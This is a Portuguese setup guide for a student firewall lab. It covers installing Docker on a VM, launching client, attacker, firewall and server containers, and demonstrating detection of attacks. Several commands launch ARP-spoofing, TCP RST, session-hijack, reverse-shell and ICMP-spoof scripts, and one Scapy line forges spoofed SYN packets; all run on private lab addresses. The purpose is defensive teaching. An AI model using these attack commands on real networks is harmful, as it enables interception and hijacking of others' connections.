# Guia — pôr o TP4 a rodar numa VM e testar

Guia completo, do zero, para instalar tudo o que é preciso numa VM Linux
(Ubuntu), arrancar o laboratório, verificar que está a funcionar, correr os
testes automáticos e demonstrar os ataques e as defesas.

Todos os comandos correm **dentro da VM**, num terminal, a partir da pasta do
projeto (exceto a secção 1, que é a preparação da máquina).

- Referência validada: **SEED Ubuntu 20.04 x86_64**, Docker 19.03.8,
  `docker-compose` 1.27.4. Noutra versão de Ubuntu funciona na mesma; só muda a
  forma de instalar o Docker (ver 1.2).
- Precisas de **acesso à internet** na VM (para descarregar o Docker, a imagem
  SEED e as dependências) e de **permissões de `sudo`**.

---

## 0. Índice

1. Instalar as aplicações e os pacotes (uma vez por VM)
2. Obter o projeto
3. Arrancar o laboratório
4. Verificar que está a funcionar
5. Correr os testes automáticos (Python)
6. Demonstrar os ataques e as defesas
7. Comandos do dia a dia (logs, reiniciar, desligar, reboot)
8. Resolução de problemas

---

## 1. Instalar as aplicações e os pacotes (uma vez por VM)

### 1.1 Ferramentas de base

```bash
sudo apt-get update
sudo apt-get install -y git curl ca-certificates
```

### 1.2 Docker e docker-compose

**Opção A — Ubuntu 20.04 / 22.04 (mais simples, igual à SEED).**
Usa os pacotes do próprio Ubuntu. O `docker-compose` fica na versão 1 (com
hífen), que é exatamente a que os scripts do projeto chamam.

```bash
sudo apt-get install -y docker.io docker-compose
```

**Opção B — Ubuntu 24.04 ou mais recente** (onde o pacote `docker-compose`
pode já não existir). Instala o Docker oficial com o plugin `compose` e cria um
atalho `docker-compose` que reencaminha para `docker compose`:

```bash
sudo apt-get install -y docker.io docker-compose-v2
```

```bash
echo -e '#!/bin/sh\nexec docker compose "$@"' | sudo tee /usr/local/bin/docker-compose >/dev/null && sudo chmod +x /usr/local/bin/docker-compose
```

### 1.3 Arrancar o serviço Docker e dar-te permissão

```bash
sudo systemctl enable --now docker
```

```bash
sudo usermod -aG docker "$USER"
```

> Depois do `usermod`, **termina a sessão e volta a entrar** (ou reinicia a VM)
> para o teu utilizador poder usar o `docker` sem `sudo`. Confirma com:

```bash
docker run --rm hello-world
```

### 1.4 Python e Scapy (só para os testes automáticos da secção 5)

A firewall em si não precisa disto na VM — corre tudo dentro do contentor. Isto
é só para poderes correr os testes unitários fora do Docker.

```bash
sudo apt-get install -y python3 python3-venv python3-pip
```

---

## 2. Obter o projeto

Se ainda não tens o repositório na VM, clona-o (troca pelo URL do teu repo):

```bash
git clone https://github.com/PauloBrochado/TP4-Firewall-Seguran-a-de-Redes.git
```

```bash
cd TP4-Firewall-Seguran-a-de-Redes
```

A partir daqui, **todos os comandos assumem que estás nesta pasta**.

> **Arquitetura (ARM vs x86).** A firewall e o atacante são construídos a partir
> de `ubuntu:20.04` (imagem multi-arquitetura), por isso correm **nativos** tanto
> numa VM ARM (Apple Silicon) como em x86 — a firewall precisa de `iptables`/NFQUEUE
> nativos para falar com o netfilter do kernel. O cliente e o servidor continuam
> na imagem SEED (amd64, emulada numa VM ARM, o que é suficiente para eles).
> Para reproduzir o ambiente SEED original da firewall numa VM x86, arranca com
> `TP4_FIREWALL_BASE=handsonsecurity/seed-ubuntu:large` à frente dos comandos de build/up.

---

## 3. Arrancar o laboratório

Isto constrói a imagem da firewall, arranca os 4 contentores (cliente, atacante,
firewall, servidor) e abre na VM a exceção de iptables que deixa o tráfego
passar entre as duas redes internas.

```bash
docker-compose config --quiet
```

```bash
docker-compose build firewall
```

```bash
TP4_PERFIL=defendida docker-compose up -d
```

```bash
sudo bash setup-host.sh apply
```

> **Importante:** o `sudo bash setup-host.sh apply` tem de correr **depois de
> cada `up`/`--force-recreate` e depois de cada reboot da VM**. As redes são
> `internal: true` e, sem estas regras, o tráfego entre as redes **não passa**.

A topologia que fica a correr:

| Contentor | IP | Papel |
|---|---|---|
| `tp4-cliente` | `10.44.10.10` | Tráfego legítimo |
| `tp4-atacante` | `10.44.10.20` | Ataques (pasta `ataques/` em `/ataques`) |
| `tp4-firewall` | `10.44.10.254` + `10.44.30.254` | Encaminha e decide |
| `tp4-servidor` | `10.44.30.10` | HTTP TCP/80 e Telnet TCP/23 |

---

## 4. Verificar que está a funcionar

### 4.1 Verificação automática (recomendada)

Recolhe todas as provas (ambiente, rotas, capacidades, FORWARD, leitor da
NFQUEUE) e faz um pedido HTTP legítimo de ponta a ponta:

```bash
bash scripts/verificar-vm.sh 2>&1 | tee logs/infraestrutura-vm.txt
```

**Resultado esperado:** termina com `TP4 servidor OK` e `HTTP 200`. Se falhar,
sai com erro e a mensagem diz o que correu mal.

### 4.2 Verificações manuais rápidas

Estado dos contentores (todos `Up`; a firewall deve ficar `healthy`):

```bash
docker-compose ps
```

Pedido legítimo cliente → servidor (deve devolver `TP4 servidor OK`):

```bash
docker exec tp4-cliente curl -fsS -m 3 http://10.44.30.10/
```

A firewall está a ler a fila e tem a regra correta (sai com código 0):

```bash
docker exec tp4-firewall bash /app/start.sh --check
```

Perfil e zonas com que a firewall arrancou:

```bash
docker logs --tail 20 tp4-firewall
```

Eventos a serem escritos (deixa a correr; Ctrl+C para sair):

```bash
tail -f logs/eventos.jsonl
```

---

## 5. Correr os testes automáticos (Python)

Fora do Docker, com um ambiente virtual só com a Scapy:

```bash
python3 -m venv .venv
```

```bash
.venv/bin/pip install -r requirements.txt
```

```bash
.venv/bin/python -B -m unittest discover -s tests -v
```

**Resultado esperado:** `OK` com todos os testes a passar. Cobrem a política por
serviço, o motor, a telemetria e as defesas (RST, hijacking, reverse shell,
sniff-and-spoof e o anti-spoofing IP↔MAC).

---

## 6. Demonstrar os ataques e as defesas

A ideia é sempre a mesma: comparar o comportamento **com defesa** e **sem
defesa**. Em cada ataque, o `modo` do detetor (ou o perfil) é o que muda.

Usa **4 terminais** (4 abas na VM):

| Terminal | Para quê |
|---|---|
| **T1 — VM** | `docker-compose`, `setup-host.sh`, ver eventos |
| **T2 — Vítima** | a sessão Telnet |
| **T3 — Atacante** | o `arp_spoof.py` (MITM) |
| **T4 — Atacante** | o script de ataque |

### 6.1 Ataques Telnet (RST e Session Hijacking)

Precisam de Telnet aberto. O perfil `ensaio_telnet` abre-o nos **primeiros
600 s** do processo da firewall.

**T1** — arrancar a firewall com Telnet permitido:

```bash
TP4_PERFIL=ensaio_telnet docker-compose up -d --no-deps --force-recreate firewall && sudo bash setup-host.sh apply
```

**T2** — abrir a sessão Telnet legítima (login `seed`, senha `dees`; escreve
`ls`, `pwd` e **deixa aberto**):

```bash
docker exec -it tp4-cliente telnet 10.44.30.10
```

**T3** — pôr o atacante em MITM por ARP spoofing (fecha **sempre** com Ctrl+C):

```bash
docker exec -it tp4-atacante python3 /ataques/arp_spoof.py --cliente 10.44.10.10 --gateway 10.44.10.254 --iface eth0
```

**T4** — o ataque RST (primeiro escreve mais um comando na T2 para o `seq`
avançar). Para uma captura de deteção garantida, usa `--desfasar`:

```bash
docker exec -it tp4-atacante python3 /ataques/rst_attack.py --iface eth0 --port 23 --direcao para-servidor --desfasar 100
```

**T4** — em alternativa, o Session Hijacking (depois escreve mais um comando na
T2 para gerar a colisão que o detetor apanha):

```bash
docker exec -it tp4-atacante python3 /ataques/session_hijack.py --iface eth0 --port 23
```

**T1** — ver os eventos do detetor:

```bash
docker exec -u 0 tp4-firewall sh -c "grep -E 'tcp_rst|tcp_session_hijacking' /logs/eventos.jsonl | tail"
```

**Com defesa vs sem defesa:** edita o `modo` do detetor em
`firewall/politica.json` (`enforce` deteta **e** descarta; `detect_only` deteta
mas deixa passar; `off` desligado) e recria a firewall com o comando da T1.
No fim, volta a `enforce`.

### 6.2 Reverse shell (contenção da ligação de volta)

A etapa 1 (injeção) é um hijacking; a etapa 2 é o servidor a abrir uma ligação
**para fora**, para o atacante. No perfil `defendida` essa ligação de saída é
descartada e rotulada `reverse_shell`. Com uma sessão Telnet ativa (ver 6.1):

```bash
docker exec -it tp4-atacante python3 /ataques/reverse_shell.py --auto --cliente 10.44.10.10 --servidor 10.44.30.10 --atacante 10.44.10.20
```

```bash
docker exec -u 0 tp4-firewall sh -c "grep reverse_shell /logs/eventos.jsonl | tail"
```

### 6.3 Sniff-and-spoof (resposta ICMP forjada)

O modo `firewall` injeta respostas ICMP sem pedido prévio, que a firewall
descarta com o rótulo `sniff_and_spoof`:

```bash
docker exec -it tp4-atacante python3 /ataques/sniff_n_spoof.py --modo firewall --servidor 10.44.30.10 --origem 10.44.10.10 --n 5
```

```bash
docker exec -u 0 tp4-firewall sh -c "grep sniff_and_spoof /logs/eventos.jsonl | tail"
```

### 6.4 Sniffing de passwords Telnet (defesa preventiva)

A escuta é passiva e indetetável; a defesa é **bloquear o Telnet** no perfil
`defendida`. Prova: com a firewall em `defendida`, o Telnet nem liga.

```bash
TP4_PERFIL=defendida docker-compose up -d --no-deps --force-recreate firewall && sudo bash setup-host.sh apply
```

```bash
docker exec -it tp4-cliente timeout 5 telnet 10.44.30.10 ; echo "saiu com $?"
```

```bash
docker exec -u 0 tp4-firewall sh -c "grep telnet_password_sniffing /logs/eventos.jsonl | tail"
```

### 6.5 Anti-spoofing IP↔MAC — teste "ligada vs desligada"

Esta defesa bloqueia um atacante que forje o IP de um utilizador válido da mesma
LAN. Está **ligada** no perfil `defendida_antispoof` e **desligada** no
`defendida`. O cliente real tem de falar primeiro (fixa o seu MAC).

**Teste com a defesa LIGADA** (o spoof deve ser bloqueado):

```bash
TP4_PERFIL=defendida_antispoof docker-compose up -d --no-deps --force-recreate firewall && sudo bash setup-host.sh apply
```

```bash
docker exec tp4-cliente curl -fsS -m 3 http://10.44.30.10/
```

```bash
docker exec tp4-atacante python3 -c "from scapy.all import IP,TCP,send; send(IP(src='10.44.10.10',dst='10.44.30.10')/TCP(sport=40000,dport=80,flags='S'),count=3,verbose=0)"
```

```bash
docker exec -u 0 tp4-firewall sh -c "grep 'MAC inconsistente' /logs/eventos.jsonl | tail"
```

> Esperado: aparecem eventos `enforcement` com `decision: "drop"` e a razão
> `MAC inconsistente`. O atacante usou o IP do cliente, mas com outro MAC.

**Teste com a defesa DESLIGADA** (o mesmo spoof deve passar):

```bash
TP4_PERFIL=defendida docker-compose up -d --no-deps --force-recreate firewall && sudo bash setup-host.sh apply
```

```bash
docker exec tp4-cliente curl -fsS -m 3 http://10.44.30.10/
```

```bash
docker exec tp4-atacante python3 -c "from scapy.all import IP,TCP,send; send(IP(src='10.44.10.10',dst='10.44.30.10')/TCP(sport=40001,dport=80,flags='S'),count=3,verbose=0)"
```

> Esperado: **não** há evento `MAC inconsistente` — o pacote forjado atravessa,
> porque sem o perfil a defesa não está ativa. É este contraste que prova que a
> defesa funciona.

> **Nota:** esta defesa depende de a NFQUEUE expor o MAC de origem (`get_hw`) no
> FORWARD. Confirma na VM que os eventos de `MAC inconsistente` aparecem; se
> nunca aparecerem mesmo com o perfil ligado, o `get_hw` não trouxe o MAC nesse
> kernel e a defesa fica inerte (ver análise crítica no relatório).

No fim das demos, volta sempre ao perfil normal:

```bash
TP4_PERFIL=defendida docker-compose up -d --no-deps --force-recreate firewall && sudo bash setup-host.sh apply
```

---

## 7. Comandos do dia a dia

Depois de **reiniciar a VM**, basta rearrancar (não é preciso novo build):

```bash
TP4_PERFIL=defendida docker-compose up -d && sudo bash setup-host.sh apply
```

Depois de **mudar código** da firewall (o código está montado, não precisa de
build):

```bash
docker-compose up -d --no-deps --force-recreate firewall && sudo bash setup-host.sh apply
```

Só é preciso `docker-compose build firewall` se mudares o `firewall/Dockerfile`.

Ver os últimos eventos:

```bash
tail -n 20 logs/eventos.jsonl
```

Desligar tudo:

```bash
docker-compose down
```

Reverter as regras de iptables da VM (opcional, para limpar):

```bash
sudo bash setup-host.sh remove
```

---

## 8. Resolução de problemas

| Sintoma | Causa provável | Solução |
|---|---|---|
| `The container name "/tp4-..." is already in use` | contentores de um arranque anterior (ex.: a pasta mudou de nome) | `docker rm -f tp4-cliente tp4-atacante tp4-firewall tp4-servidor` e volta a fazer `up` |
| `a network with name tp4-lan-... exists but was not created for project` | redes antigas reutilizadas | aviso inofensivo; para limpar: `docker network rm tp4-lan-clientes tp4-lan-servidores` (com o lab em baixo) |
| Tráfego não passa (100 % perda) | faltou o `setup-host.sh apply` | corre `sudo bash setup-host.sh apply` |
| `docker: permission denied` | o utilizador ainda não está no grupo `docker` | `sudo usermod -aG docker "$USER"` e **reinicia a sessão** |
| `docker-compose: command not found` (Ubuntu novo) | só tens o `docker compose` v2 | aplica o atalho da secção 1.2, opção B |
| A firewall fica `unhealthy` ou `Exited` | o `firewall.py` não arrancou / sem leitor na fila | `docker logs tp4-firewall`; confirma com `docker exec tp4-firewall bash /app/start.sh --check` |
| `nem iptables-legacy nem iptables-nft funcionam neste kernel` | imagem amd64 da firewall numa VM ARM (emulação não fala com o netfilter) | já resolvido: a firewall/atacante usam base `ubuntu:20.04` nativa; refaz o build (`docker compose build firewall`) |
| `No space left on device` | disco da VM cheio | `docker builder prune -af` e `docker image prune -af`; confirma com `df -h /` |
| Telnet liga mas sem login | ARP spoofing preso de um teste anterior | `docker-compose up -d --force-recreate cliente atacante` e fecha o `arp_spoof.py` com Ctrl+C |
| Tudo descartado pela `politica` | a janela de 600 s do `ensaio_telnet` expirou | recria a firewall e corre o teste dentro dos 600 s |
| `Operation not permitted` no Scapy (atacante) | falta a capacidade `NET_RAW` | já está no `docker-compose.yml`; confirma que não o alteraste |
| `tcpdump: Operation not permitted` na firewall | o contentor não captura | não uses tcpdump na firewall; usa os contadores do iptables e o `eventos.jsonl` |
| O build falha a instalar pacotes | a VM está sem internet | confirma a ligação; o build precisa de aceder aos repositórios |

---

Para o detalhe de cada ataque e detetor, vê os READMEs em `docs/Nelson/` e a
validação em [docs/firewall/VALIDACAO-FIREWALL.md](firewall/VALIDACAO-FIREWALL.md).
